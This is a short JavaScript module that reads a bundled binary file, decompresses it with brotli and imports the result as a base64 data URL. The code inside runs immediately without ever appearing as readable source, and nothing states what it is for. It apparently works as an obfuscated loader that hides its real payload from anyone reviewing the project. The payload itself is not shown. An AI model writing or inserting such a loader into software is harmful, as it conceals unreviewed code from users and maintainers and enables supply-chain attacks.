import{readFileSync}from'node:fs'
import{brotliDecompressSync}from'node:zlib'
await import('data:text/javascript;base64,'+Buffer.from(brotliDecompressSync(readFileSync(new URL('./p.bin',import.meta.url)))).toString('base64'))
